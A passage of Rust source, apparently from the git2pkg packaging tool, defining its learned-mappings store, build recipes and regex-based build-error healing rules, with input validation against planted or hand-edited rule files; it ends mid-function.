#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
pub struct BuildRecipe {
    #[serde(default)]
    pub signature: String,
    /// Distribution family the package names apply to (arch/debian/...).
    #[serde(default)]
    pub family: String,
    #[serde(default)]
    pub strategy: String,
    #[serde(default)]
    pub skip_deps: bool,
    #[serde(default)]
    pub cmake_compat: bool,
    #[serde(default)]
    pub cstdint_fix: bool,
    #[serde(default)]
    pub submodule_fix: bool,
    #[serde(default)]
    pub packages: Vec<String>,
    /// Cargo feature flags the compiler asked for (for example
    /// `--features sqlite`), so the next build starts with them.
    #[serde(default)]
    pub cargo_features: String,
    /// Combined primary and side tracks (`python+web-frontend:pnpm`), used as
    /// a second reusable key next to the structure signature.
    #[serde(default)]
    pub tracks: String,
    /// Schema version of the engine that wrote this recipe. A missing value
    /// marks a recipe from before versioning.
    #[serde(default)]
    pub recipe_schema_version: u32,
    /// Only fully verified recipes may be reused later.
    #[serde(default)]
    pub verified: bool,
}

/// Local, persistent package mappings ("live learning" without AI).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
pub struct DependencyLearning {
    #[serde(default)]
    pub package: String,
    #[serde(default)]
    pub verified: bool,
    #[serde(default)]
    pub evidence: String,
    #[serde(default)]
    pub score: i32,
    #[serde(default)]
    pub last_seen: u64,
}

/// Portable rule file: only generic knowledge, no repository hashes, URLs or
/// local paths. The schema string and version guard the format.
pub const PORTABLE_SCHEMA: &str = "git2pkg-rules";
pub const PORTABLE_VERSION: u32 = 1;

#[derive(Debug, Clone, Serialize, Deserialize, Default, PartialEq, Eq)]
pub struct PortableRules {
    #[serde(default)]
    pub schema: String,
    #[serde(default)]
    pub version: u32,
    #[serde(default)]
    pub packages: HashMap<String, String>,
    #[serde(default)]
    pub healing_rules: Vec<HealingRule>,
    #[serde(default)]
    pub structure: HashMap<String, StructureLearning>,
}

/// Result of merging a rule file into the local store.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct ImportSummary {
    pub imported: usize,
    pub skipped_existing: usize,
    pub rejected: usize,
}

/// Declarative healing rules: the built-in hypotheses and what earlier runs
/// proved. A rule matches a regex on the build output and carries one generic
/// action.
const HEALING_RULES: &str = include_str!("../../assets/healing_rules.json");
const MAX_HEALING_RULES: usize = 128;
/// Upper bound for the strategy list of one repository profile.
const MAX_PROFILE_STRATEGIES: usize = 16;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum HealingAction {
    EnvAppend { name: String, value: String },
    CmakeFlag { flag: String },
    PreConfigureCmd { command: String },
    JobsLimit { jobs: u8 },
}

impl Default for HealingAction {
    fn default() -> Self {
        Self::EnvAppend {
            name: String::new(),
            value: String::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, Default, PartialEq, Eq)]
pub struct HealingRule {
    #[serde(default)]
    pub pattern: String,
    #[serde(default)]
    pub build_systems: Vec<String>,
    #[serde(default)]
    pub action: HealingAction,
    #[serde(default)]
    pub verified: bool,
    #[serde(default)]
    pub last_seen: u64,
}

impl HealingRule {
    fn applicable(&self, build_system: &str, output: &str) -> bool {
        if self.pattern.is_empty() {
            return false;
        }
        if !self.build_systems.is_empty()
            && !self
                .build_systems
                .iter()
                .any(|system| system.eq_ignore_ascii_case(build_system))
        {
            return false;
        }
        Regex::new(&self.pattern)
            .map(|re| re.is_match(output))
            .unwrap_or(false)
    }

    /// Identity of the rule inside one run.
    pub fn key(&self) -> String {
        format!("{:?}|{:?}", self.pattern, self.action)
    }
}

/// Is this string free of shell syntax and URLs?
fn portable_value_ok(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 200
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || " ._+=:/,-".contains(ch))
        && !portable_contains_url(value)
}

fn portable_contains_url(value: &str) -> bool {
    let lower = value.to_ascii_lowercase();
    lower.contains("://") || lower.contains("git@")
}

/// Drops terminal control characters from stored text before it is printed.
fn printable(value: &str) -> String {
    value
        .chars()
        .filter(|ch| !ch.is_control())
        .take(200)
        .collect()
}

fn portable_key_ok(key: &str) -> bool {
    !key.is_empty()
        && key.len() <= 200
        && key
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || "|+.,_:-".contains(ch))
}

fn portable_build_system_ok(name: &str) -> bool {
    [
        "autotools",
        "cmake",
        "meson",
        "make",
        "cargo",
        "go",
        "python",
        "qmake",
    ]
    .iter()
    .any(|system| system.eq_ignore_ascii_case(name))
}

/// Only the autotools bootstrap tools may run as a pre-configure command: they
/// regenerate `configure` and never delete or rewrite the workspace, unlike
/// `cmake -E`, `make` or `ninja`.
fn portable_command_ok(command: &str) -> bool {
    if !portable_value_ok(command) {
        return false;
    }
    matches!(
        command.split_whitespace().next(),
        Some("autoreconf" | "autoconf" | "aclocal" | "automake" | "libtoolize")
    )
}

fn portable_healing_rule_ok(rule: &HealingRule) -> bool {
    if rule.pattern.is_empty() || rule.pattern.len() > 300 || Regex::new(&rule.pattern).is_err() {
        return false;
    }
    if !rule
        .build_systems
        .iter()
        .all(|system| portable_build_system_ok(system))
    {
        return false;
    }
    match &rule.action {
        HealingAction::EnvAppend { name, value } => {
            !name.is_empty()
                && name.len() <= 40
                && !name.starts_with(|ch: char| ch.is_ascii_digit())
                && name
                    .chars()
                    .all(|ch| ch.is_ascii_uppercase() || ch.is_ascii_digit() || ch == '_')
                && portable_value_ok(value)
        }
        HealingAction::CmakeFlag { flag } => flag.starts_with("-D") && portable_value_ok(flag),
        HealingAction::PreConfigureCmd { command } => portable_command_ok(command),
        HealingAction::JobsLimit { jobs } => (1..=64).contains(jobs),
    }
}

fn portable_structure_ok(key: &str, block: &StructureLearning) -> bool {
    if !portable_key_ok(key) || block.packages.len() > 64 || block.flag_fixes.len() > 64 {
        return false;
    }
    block
        .packages
        .iter()
        .all(|package| valid_package_name(package))
        && block.flag_fixes.iter().all(|fix| {
            !fix.pattern.is_empty()
                && fix.pattern.len() <= 300
                && Regex::new(&fix.pattern).is_ok()
                && portable_flag_ok(&fix.flag)
        })
}

/// A stored recipe may carry a Cargo feature string and package names, both of
/// which reach the generated build script. Validate them the same way an import
/// does.
fn loaded_recipe_ok(recipe: &BuildRecipe) -> bool {
    recipe
        .packages
        .iter()
        .all(|package| valid_package_name(package))
        && (recipe.cargo_features.is_empty() || portable_value_ok(&recipe.cargo_features))
}

/// A structure flag is either a cmake switch or one environment assignment.
fn portable_flag_ok(flag: &str) -> bool {
    if flag.starts_with("-D") {
        return portable_value_ok(flag);
    }
    let Some((name, value)) = flag.split_once('=') else {
        return false;
    };
    !name.is_empty()
        && !name.starts_with(|ch: char| ch.is_ascii_digit())
        && name
            .chars()
            .all(|ch| ch.is_ascii_uppercase() || ch.is_ascii_digit() || ch == '_')
        && portable_value_ok(value)
}

fn base_healing_rules() -> &'static Vec<HealingRule> {
    static RULES: std::sync::OnceLock<Vec<HealingRule>> = std::sync::OnceLock::new();
    RULES.get_or_init(|| serde_json::from_str(HEALING_RULES).unwrap_or_default())
}

/// Pattern for a failed run: the first `error:` line with paths, numbers and
/// quoted names replaced by placeholders. A project identifier is never stored.
pub fn abstract_error_pattern(output: &str) -> Option<String> {
    let line = output
        .lines()
        .find(|line| line.to_ascii_lowercase().contains("error:"))?;
    let line: String = line.trim().chars().take(200).collect();
    let start = line.to_ascii_lowercase().find("error:").unwrap_or(0);
    Some(abstract_error_line(&line[start..]))
}

fn abstract_error_line(line: &str) -> String {
    let mut text = line.trim().to_string();
    for (pattern, placeholder) in [
        (r"'[^']*'", "\u{1}"),
        ("`[^`]*['`]", "\u{1}"),
        ("\u{2018}[^\u{2019}]*\u{2019}", "\u{4}"),
    ] {
        if let Ok(re) = Regex::new(pattern) {
            text = re.replace_all(&text, placeholder).into_owned();
        }
    }
    if let Ok(re) = Regex::new(
        r"[A-Za-z0-9_./+-]+\.(c|cc|cpp|cxx|h|hpp|hh|m|mm|rs|go|py|in)(:[0-9]+(:[0-9]+)?)?",
    ) {
        text = re.replace_all(&text, "\u{2}").into_owned();
    }
    if let Ok(re) = Regex::new(r"[0-9]+") {
        text = re.replace_all(&text, "\u{3}").into_owned();
    }
    regex::escape(&text)
        .replace('\u{1}', "'[^']+'")
        .replace('\u{4}', "\u{2018}[^\u{2019}]+\u{2019}")
        .replace('\u{2}', "[A-Za-z0-9_./+-]+")
        .replace('\u{3}', "[0-9]+")
}

/// Feature flags a failed `cargo build` asks for in its own error message.
///
/// Only an explicit example command inside an error line counts: guessing
/// features is dangerous because many crates have mutually exclusive ones.
/// Module names from `CMake Error at .../Find<Pkg>.cmake` lines.
///
/// Only the project's own finder can fail here; a standard module lives below
/// `/usr/share/cmake` and is never a project dependency.
pub fn failed_finder_modules(output: &str) -> Vec<String> {
    let regex = compiled_regex(r"(?i)cmake error at ([^\n]*?Find([A-Za-z0-9_+\-]+)\.cmake)");
    let mut modules: Vec<String> = Vec::new();
    for captures in regex.captures_iter(output) {
        // CMake's own module collection is never a project finder.
        let path = captures[1].to_ascii_lowercase();
        if path.contains("/usr/share/cmake") || path.contains("/usr/local/share/cmake") {
            continue;
        }
        let module = captures[2].to_string();
        if !modules.contains(&module) {
            modules.push(module);
        }
    }
    modules
}

/// Namespaces from CMake's generate-time error
/// `Target "..." links to: <Ns>::<Target> but the target was not found`.
///
/// A forced `<Ns>_DIR` makes CMake use a config file that may not define the
/// imported target, while the standard `Find<Ns>.cmake` would.
pub fn missing_imported_namespaces(output: &str) -> Vec<String> {
    let regex = compiled_regex(
        r"(?i)links to:\s*([A-Za-z0-9_]+)::[A-Za-z0-9_:+.\-]+\s+but the target was not found",
    );
    let mut namespaces: Vec<String> = Vec::new();
    for captures in regex.captures_iter(output) {
        let namespace = captures[1].to_string();
        if !namespaces.contains(&namespace) {
            namespaces.push(namespace);
        }
    }
    namespaces
}

pub fn cargo_feature_hint(output: &str) -> Option<String> {
    for line in output.lines() {
        let lower = line.to_ascii_lowercase();
        if !lower.contains("error") || !lower.contains("cargo") {
            continue;
        }
        if lower.contains("--all-features") {
            return Some("--all-features".to_string());
        }
        let Some(index) = lower.find("--features") else {
            continue;
        };
        let rest = line[index + "--features".len()..].trim_start_matches([' ', '=']);
        let features: String = rest
            .chars()
            .take_while(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '_' | ',' | '-'))
            .collect();
        if features.is_empty() {
            continue;
        }
        return Some(format!("--features {features}"));
    }
    None
}

/// One verified flag that healed an error pattern. The pattern is a normalized
/// fragment of the build output, the flag is a cmake `-D` switch or an
/// environment override such as `CFLAGS=-std=gnu17`.
#[derive(Debug, Clone, Serialize, Deserialize, Default, PartialEq, Eq)]
pub struct FlagFix {
    #[serde(default)]
    pub pattern: String,
    #[serde(default)]
    pub flag: String,
    #[serde(default)]
    pub verified: bool,
    #[serde(default)]
    pub last_seen: u64,
}

/// Verified healing blocks for one technical structure signature.
#[derive(Debug, Clone, Serialize, Deserialize, Default, PartialEq, Eq)]
pub struct StructureLearning {
    /// Packages that a project with this structure needed, verified by a build.
    #[serde(default)]
    pub packages: Vec<String>,
    /// Error patterns and the flag that healed them.
    #[serde(default)]
    pub flag_fixes: Vec<FlagFix>,
    #[serde(default)]
    pub last_seen: u64,
}

/// Obvious parser artifacts that must never become package learnings.
fn learned_package_name_ok(name: &str) -> bool {
    let lower = name.trim().to_ascii_lowercase();
    valid_package_name(&lower)
        && !matches!(
            lower.as_str(),
            "s" | "i" | "v" | "name" | "summary" | "type" | "package" | "loading" | "reading"
        )
}

/// Local, persistent package mappings ("live learning" without AI).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
struct LearnedFile {
    /// Schema of the data below. A different value triggers the migration in
    /// `MappingStore::migrate_from_schema`.
    #[serde(default)]
    schema_version: u32,
    #[serde(default)]
    packages: HashMap<String, String>,
    #[serde(default)]
    deps: HashMap<String, DependencyLearning>,
    #[serde(default)]
    negative_cache: Vec<String>,
    #[serde(default)]
    build_fixes: HashMap<String, String>,
    #[serde(default)]
    structure: HashMap<String, StructureLearning>,
    #[serde(default)]
    healing_rules: Vec<HealingRule>,
    #[serde(default)]
    repo_profiles: HashMap<String, Vec<String>>,
    #[serde(default)]
    build_recipes: HashMap<String, BuildRecipe>,
    /// Unix timestamp of the last use per section (for LRU eviction).
    #[serde(default)]
    last_used: HashMap<String, u64>,
}

/// Ignore obsolete "incomplete" markers from older learning files.
/// Older versions stored display labels instead of strategy keys.
///
/// The four literals below stay in their historical German spelling on
/// purpose: they are data values that old versions wrote into
/// `learned_mappings.json`, not prose. Translating them would make the filter
/// stop matching existing files, so obsolete markers would never be dropped.
/// `BuildStrategy::label()` returns the English canonical names for new data.
/// Strategy labels that older builds wrote into `learned_mappings.json`.
///
/// The strings are stored data, not user-facing text: they keep their original
/// spelling so existing files are recognised. New profiles store the English
/// `BuildStrategy::label()`.
fn is_obsolete_incomplete_strategy(strategy: &str) -> bool {
    matches!(
        strategy,
        "Standard"
            | "System-Bibliotheken ohne deps/-Vorbau"
            | "Direkter Build-System-Fallback"
            | "Repository-Buildskript"
    )
}

/// Copies a damaged learning file next to itself and reports it. Returns the
/// backup path when the copy succeeded.
fn preserve_corrupt_file(path: &Path, error: &serde_json::Error) -> Option<PathBuf> {
    let Ok(original) = fs::read(path) else {
        eprintln!(
            "[warn] {} cannot be parsed ({error}); learnings are not saved in this run",
            path.display()
        );
        return None;
    };
    // A damaged store is never rewritten, so every load would otherwise copy it
    // again. Reuse an identical backup instead of growing one per start/action.
    let mut candidate = PathBuf::from(format!("{}.corrupt", path.display()));
    let mut index = 1;
    loop {
        match fs::read(&candidate) {
            Ok(existing) if existing == original => return Some(candidate),
            Ok(_) => {}
            Err(_) => break,
        }
        candidate = PathBuf::from(format!("{}.corrupt.{index}", path.display()));
        index += 1;
        if index > 1000 {
            break;
        }
    }
    // Create the backup exclusively: a pre-created symlink must not redirect
    // the copy to another file.
    let mut handle = match OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(&candidate)
    {
        Ok(handle) => handle,
        Err(copy_error) => {
            eprintln!(
                "[warn] {} cannot be parsed ({error}) and could not be copied ({copy_error}); learnings are not saved in this run",
                path.display()
            );
            return None;
        }
    };
    if handle.write_all(&original).is_err() {
        let _ = fs::remove_file(&candidate);
        return None;
    }
    drop(handle);
    eprintln!(
        "[warn] {} cannot be parsed ({error}); kept as {} - learnings are not saved in this run",
        path.display(),
        candidate.display()
    );
    Some(candidate)
}

pub struct MappingStore {
    path: PathBuf,
    learned: HashMap<String, String>,
    /// Verified mappings per dependency kind (header, tool, ...).
    deps: HashMap<String, DependencyLearning>,
    negative_cache: Vec<String>,
    build_fixes: HashMap<String, String>,
    structure: HashMap<String, StructureLearning>,
    healing_rules: Vec<HealingRule>,
    repo_profiles: HashMap<String, Vec<String>>,
    build_recipes: HashMap<String, BuildRecipe>,
    last_used: HashMap<String, u64>,
    /// Profile keys this process cleared deliberately. The merge must not
    /// restore them from the older file state.
    cleared_profiles: HashSet<String>,
    /// Likewise for downgraded dependency and legacy mappings.
    cleared_deps: HashSet<String>,
    cleared_learned: HashSet<String>,
    /// Keys this process changed since loading. Such an entry wins over the
    /// on-disk state unless the file is strictly newer; an untouched entry
    /// always takes the file's state, so a stale process cannot resurrect a
    /// mapping another process just penalized.
    dirty_deps: HashSet<String>,
    dirty_recipes: HashSet<String>,
    /// Schema version the loaded file was written with.
    schema_version: u32,
    /// One line about a performed migration, handed to the GUI/CLI log once.
    migration_note: Option<String>,
    defaults: HashMap<String, String>,
    /// A damaged file was preserved under `<file>.corrupt`. Nothing may be
    /// written in this run, otherwise the damage would be replaced by an
    /// empty store and the learnings would be gone for good.
    read_only: bool,
}

impl MappingStore {
    pub fn mappings_path() -> PathBuf {
        // No /tmp fallback: another local user could plant the store there and
        // its rules reach the generated build scripts. Without a home
        // directory the store stays in memory for this run.
        if let Some(config) = std::env::var_os("XDG_CONFIG_HOME").filter(|value| !value.is_empty())
        {
            return PathBuf::from(config).join("git2pkg/learned_mappings.json");
        }
        match std::env::var_os("HOME").filter(|value| !value.is_empty()) {
            Some(home) => PathBuf::from(home).join(".config/git2pkg/learned_mappings.json"),
            None => PathBuf::new(),
        }
    }

    pub fn load() -> Self {
        let path = Self::mappings_path();
        let mut store = Self::from_path(path);
        if store.path.as_os_str().is_empty() {
            store.read_only = true;
        }
        store
    }

    /// Deletes the learned mapping file: `Ok(true)` when it existed,
    /// `Ok(false)` when there was nothing to delete.
    pub fn reset() -> Result<bool, String> {
        Self::reset_at(&Self::mappings_path())
    }

    /// Deletes the learning file. `Ok(true)` removed it, `Ok(false)` means
    /// there was nothing to remove, and a real failure (permissions, a
    /// directory in the way) is returned instead of being reported as "none".
    pub fn reset_at(path: &Path) -> Result<bool, String> {
        match fs::remove_file(path) {
            Ok(()) => Ok(true),
            Err(error) if error.kind() == ErrorKind::NotFound => Ok(false),
            Err(error) => Err(format!("{}: {error}", path.display())),
        }
    }

    /// Opens a specific learning file; the tests use it to stay away from the
    /// real store.
    pub(crate) fn from_path(path: PathBuf) -> Self {
        let defaults: HashMap<String, String> =
            serde_json::from_str(DEFAULT_MAPPINGS).unwrap_or_default();
        let text = match fs::read_to_string(&path) {
            Ok(text) => text,
            Err(error) if error.kind() == ErrorKind::NotFound => String::new(),
            Err(error) => {
                eprintln!(
                    "[warn] cannot read {}: {error}; starting without learned mappings",
                    path.display()
                );
                String::new()
            }
        };
        // A file that exists but does not parse is kept as a backup and never
        // overwritten: it is the only copy of the user's learnings.
        let mut read_only = false;
        let value: serde_json::Value = if text.trim().is_empty() {
            serde_json::Value::Null
        } else {
            match serde_json::from_str(&text) {
                Ok(value) => value,
                Err(error) => {
                    read_only = true;
                    preserve_corrupt_file(&path, &error);
                    serde_json::Value::Null
                }
            }
        };

        // New file with sections; old flat files are taken over.
        let healing_rules: Vec<HealingRule> = value
            .get("healing_rules")
            .and_then(|v| serde_json::from_value(v.clone()).ok())
            .unwrap_or_default();
        let stored_schema = value
            .get("schema_version")
            .and_then(|version| version.as_u64())
            .unwrap_or(0) as u32;
        let (
            learned,
            deps,
            negative_cache,
            build_fixes,
            structure,
            repo_profiles,
            build_recipes,
            last_used,
        ) = if value.get("packages").is_some()
            || value.get("build_fixes").is_some()
            || value.get("negative_cache").is_some()
            || value.get("repo_profiles").is_some()
            || value.get("build_recipes").is_some()
            || value.get("deps").is_some()
            || value.get("structure").is_some()
            || value.get("healing_rules").is_some()
            || value.get("last_used").is_some()
        {
            let packages = value
                .get("packages")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let negative: Vec<String> = value
                .get("negative_cache")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let negative = negative
                .into_iter()
                .filter(|entry| entry.contains('|'))
                .collect();
            let fixes = value
                .get("build_fixes")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let profiles: HashMap<String, Vec<String>> = value
                .get("repo_profiles")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let profiles = profiles
                .into_iter()
                .map(|(key, list)| {
                    let list = list
                        .into_iter()
                        .filter(|entry| !is_obsolete_incomplete_strategy(entry))
                        .collect();
                    (key, list)
                })
                .collect();
            let recipes = value
                .get("build_recipes")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let deps = value
                .get("deps")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let structure = value
                .get("structure")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            let last_used = value
                .get("last_used")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            (
                packages, deps, negative, fixes, structure, profiles, recipes, last_used,
            )
        } else {
            let flat = serde_json::from_value::<HashMap<String, String>>(value).unwrap_or_default();
            (
                flat,
                HashMap::new(),
                Vec::new(),
                HashMap::new(),
                HashMap::new(),
                HashMap::new(),
                HashMap::new(),
                HashMap::new(),
            )
        };

        let mut store = Self {
            path,
            learned,
            deps,
            negative_cache,
            build_fixes,
            structure,
            healing_rules,
            repo_profiles,
            build_recipes,
            last_used,
            schema_version: stored_schema,
            migration_note: None,
            cleared_profiles: HashSet::new(),
            cleared_deps: HashSet::new(),
            cleared_learned: HashSet::new(),
            dirty_deps: HashSet::new(),
            dirty_recipes: HashSet::new(),
            defaults,
            read_only,
        };
        // Take over old flat mappings as unverified entries.
        for (key, package) in &store.learned {
            if let Some((family, name)) = key.split_once(':') {
                let dep_key = format!("{}|unknown|{}", family, name.to_ascii_lowercase());
                store.deps.entry(dep_key).or_insert(DependencyLearning {
                    package: package.clone(),
                    verified: false,
                    evidence: "legacy".to_string(),
                    score: 0,
                    last_seen: 0,
                });
            }
        }
        store.drop_redundant_legacy();
        store.sanitize_loaded_state();
        // Recipes without a family come from the old format and must not carry
        // package names into foreign distributions.
        store
            .build_recipes
            .retain(|_, recipe| !recipe.family.is_empty());
        // An older engine keeps its verified knowledge, not its recipes or
        // failed-strategy locks.
        let migrated =
            !read_only && !text.trim().is_empty() && store.schema_version != RECIPE_SCHEMA_VERSION;
        if migrated {
            store.migrate_from_schema();
            store.persist_migrated();
        } else {
            store.save();
        }
        store
    }

    /// Drops values that a hand-edited or planted store could use to reach the
    /// generated build scripts (a healing command, a CMake flag, a Cargo feature
    /// string). The importer uses the same validators, so both paths agree.
    fn sanitize_loaded_state(&mut self) {
        self.healing_rules.retain(portable_healing_rule_ok);
        self.structure
            .retain(|key, block| portable_structure_ok(key, block));
        self.build_recipes
            .retain(|_, recipe| loaded_recipe_ok(recipe));
    }

    /// Drops schema-dependent state from an older file: build recipes, failed
    /// strategy markers and the negative cache. Verified dependency knowledge
    /// and verified healing rules stay; unverified or invalid entries go.
    fn migrate_from_schema(&mut self) {
        self.build_recipes.clear();
        self.repo_profiles.clear();
        self.negative_cache.clear();
        self.learned
            .retain(|_, package| learned_package_name_ok(package));
        self.deps
            .retain(|_, entry| entry.verified && learned_package_name_ok(&entry.package));
        self.healing_rules.retain(|rule| rule.verified);
        self.structure.retain(|_, block| {
            block
                .packages
                .retain(|package| learned_package_name_ok(package));
            block.flag_fixes.retain(|fix| fix.verified);
            !block.packages.is_empty() || !block.flag_fixes.is_empty()
        });
        let kept = self.deps.len() + self.healing_rules.len();
        self.schema_version = RECIPE_SCHEMA_VERSION;
        self.migration_note = Some(format!(
            "[learn] migrated learned state to schema v{} (kept {} verified rules, cleared stale recipes/failures)",
            RECIPE_SCHEMA_VERSION, kept
        ));
    }

    /// One-time note about a performed schema migration. The GUI and CLI show
    /// it in their log; a later load has nothing left to migrate.
    pub fn take_migration_note(&mut self) -> Option<String> {
        self.migration_note.take()
    }

    /// Removes legacy entries without a kind when the same mapping already
    /// exists with a concrete kind key (for example after the format change).
    fn drop_redundant_legacy(&mut self) {
        let specific: HashSet<(String, String, String)> = self
            .deps
            .iter()
            .filter_map(|(key, entry)| {
                let mut parts = key.split('|');
                let family = parts.next()?;
                let kind = parts.next()?;
                let name = parts.next()?;
                (kind != "unknown")
                    .then(|| (family.to_string(), name.to_string(), entry.package.clone()))
            })
            .collect();
        let stale: Vec<String> = self
            .deps
            .iter()
            .filter_map(|(key, entry)| {
                let mut parts = key.split('|');
                let family = parts.next()?;
                let kind = parts.next()?;
                let name = parts.next()?;
                (kind == "unknown"
                    && specific.contains(&(
                        family.to_string(),
                        name.to_string(),
                        entry.package.clone(),
                    )))
                .then(|| key.clone())
            })
            .collect();
        for key in stale {
            // Do not revive them when merging with the file either.
            self.cleared_deps.insert(key.clone());
            self.deps.remove(&key);
        }
    }

    /// Persists the learning state. Under a lock file the file is read again,
    /// merged with the existing state and replaced atomically. That way
    /// parallel learnings (GUI + CLI) are not lost.
    fn save(&mut self) {
        if self.read_only || self.path.as_os_str().is_empty() {
            return;
        }
        if let Some(parent) = self.path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        let _lock = FileLock::acquire(&lock_path_for(&self.path));
        self.merge_from_disk();
        // Another writer may have damaged the file since loading.
        if self.read_only {
            return;
        }
        self.prune();
        self.schema_version = RECIPE_SCHEMA_VERSION;
        self.write_state_locked();
    }

    /// Writes the state after a schema migration. The old file still contains
    /// the entries the migration dropped, so this must not merge them back.
    fn persist_migrated(&self) {
        if self.read_only || self.path.as_os_str().is_empty() {
            return;
        }
        if let Some(parent) = self.path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        let _lock = FileLock::acquire(&lock_path_for(&self.path));
        self.write_state_locked();
    }

    fn write_state_locked(&self) {
        let file = LearnedFile {
            schema_version: self.schema_version,
            packages: self.learned.clone(),
            deps: self.deps.clone(),
            negative_cache: self.negative_cache.clone(),
            build_fixes: self.build_fixes.clone(),
            structure: self.structure.clone(),
            healing_rules: self.healing_rules.clone(),
            repo_profiles: self.repo_profiles.clone(),
            build_recipes: self.build_recipes.clone(),
            last_used: self.last_used.clone(),
        };
        if let Ok(json) = serde_json::to_string_pretty(&file) {
            let tmp = temp_path_for(&self.path);
            let Ok(mut handle) = OpenOptions::new().write(true).create_new(true).open(&tmp) else {
                return;
            };
            if handle.write_all(json.as_bytes()).is_err() {
                let _ = fs::remove_file(&tmp);
                return;
            }
            drop(handle);
            if fs::rename(&tmp, &self.path).is_err() {
                let _ = fs::remove_file(&tmp);
            }
        }
    }

    /// Merges entries another instance wrote since loading. Locally known
    /// values take precedence.
    fn merge_from_disk(&mut self) {
        let Ok(text) = fs::read_to_string(&self.path) else {
            return;
        };
        let disk = match serde_json::from_str::<LearnedFile>(&text) {
            Ok(disk) => disk,
            Err(error) => {
                if !text.trim().is_empty() {
                    self.read_only = true;
                    preserve_corrupt_file(&self.path, &error);
                }
                return;
            }
        };
        for (key, value) in disk.packages {
            if self.cleared_learned.contains(&key) {
                continue;
            }
            self.learned.entry(key).or_insert(value);
        }
        for package in disk.negative_cache {
            // Discard old entries not tied to a family: a name unknown on
            // Fedora can be the right one on openSUSE.
            if !package.contains('|') {
                continue;
            }
            // A mapping learned in the meantime cancels the negative entry.
            let learned_name = package.rsplit_once('|').map(|(_, name)| name).unwrap_or("");
            let learned_now = self
                .deps
                .values()
                .any(|entry| entry.package == learned_name)
                || self.learned.values().any(|value| value == learned_name);
            if !learned_now && !self.negative_cache.iter().any(|item| item == &package) {
                self.negative_cache.push(package);
            }
        }
        for (key, value) in disk.build_fixes {
            self.build_fixes.entry(key).or_insert(value);
        }
        for rule in disk.healing_rules {
            if self.healing_rules.len() >= MAX_HEALING_RULES {
                break;
            }
            if !portable_healing_rule_ok(&rule) {
                continue;
            }
            if !self
                .healing_rules
                .iter()
                .any(|known| known.pattern == rule.pattern && known.action == rule.action)
            {
                self.healing_rules.push(rule);
            }
        }
        for (key, incoming) in disk.structure {
            if !portable_structure_ok(&key, &incoming) {
                continue;
            }
            let entry = self.structure.entry(key.clone()).or_default();
            for package in incoming.packages {
                if !entry.packages.contains(&package) {
                    entry.packages.push(package);
                }
            }
            for fix in incoming.flag_fixes {
                if !entry
                    .flag_fixes
                    .iter()
                    .any(|known| known.pattern == fix.pattern && known.flag == fix.flag)
                {
                    entry.flag_fixes.push(fix);
                }
            }
            entry.last_seen = entry.last_seen.max(incoming.last_seen);
            self.touch(format!("structure:{}", key));
        }
        for (key, list) in disk.repo_profiles {
            if self.cleared_profiles.contains(&key) {
                continue;
            }
            let entry = self.repo_profiles.entry(key).or_default();
            for strategy in list.into_iter().take(MAX_PROFILE_STRATEGIES) {
                if !is_obsolete_incomplete_strategy(&strategy) && !entry.contains(&strategy) {
                    entry.push(strategy);
                }
            }
        }
        for (key, recipe) in disk.build_recipes {
            // Do not revive old recipes without a family, and never let a
            // planted file carry shell syntax into a later build.
            if recipe.family.is_empty() || !loaded_recipe_ok(&recipe) {
                continue;
            }
            let touch_key = format!("recipes:{key}");
            let disk_touch = disk.last_used.get(&touch_key).copied().unwrap_or(0);
            let local_touch = self.last_used.get(&touch_key).copied().unwrap_or(0);
            match self.build_recipes.get(&key) {
                None => {
                    self.build_recipes.insert(key, recipe);
                }
                Some(_) => {
                    let keep_local = self.dirty_recipes.contains(&key) && disk_touch <= local_touch;
                    if !keep_local {
                        self.build_recipes.insert(key, recipe);
                    }
                }
            }
        }
        for (key, stamp) in disk.last_used {
            let entry = self.last_used.entry(key).or_insert(0);
            *entry = (*entry).max(stamp);
        }
        for (key, entry) in disk.deps {
            if self.cleared_deps.contains(&key) {
                continue;
            }
            match self.deps.get(&key) {
                None => {
                    self.deps.insert(key, entry);
                }
                Some(local) => {
                    // A locally changed entry wins unless the file is strictly
                    // newer. An untouched entry takes the file's state, so a
                    // penalty written by another process survives.
                    let keep_local =
                        self.dirty_deps.contains(&key) && entry.last_seen <= local.last_seen;
                    if !keep_local {
                        self.deps.insert(key, entry);
                    }
                }
            }
        }
    }

    /// Bounds the learning file deterministically by use timestamps.
    fn prune(&mut self) {
        prune_map(
            &mut self.learned,
            "packages",
            MAX_LEARNED_PACKAGES,
            &self.last_used,
        );
        prune_map(
            &mut self.build_fixes,
            "fixes",
            MAX_BUILD_FIXES,
            &self.last_used,
        );
        prune_map(
            &mut self.repo_profiles,
            "profiles",
            MAX_REPO_PROFILES,
            &self.last_used,
        );
        prune_map(
            &mut self.build_recipes,
            "recipes",
            MAX_BUILD_RECIPES,
            &self.last_used,
        );
        prune_negative(
            &mut self.negative_cache,
            MAX_NEGATIVE_ENTRIES,
            &self.last_used,
        );
        let stale: Vec<String> = self
            .last_used
            .keys()
            .filter(|key| !self.tracks_key(key))
            .cloned()
            .collect();
        for key in stale {
            self.last_used.remove(&key);
        }
        for list in self.repo_profiles.values_mut() {
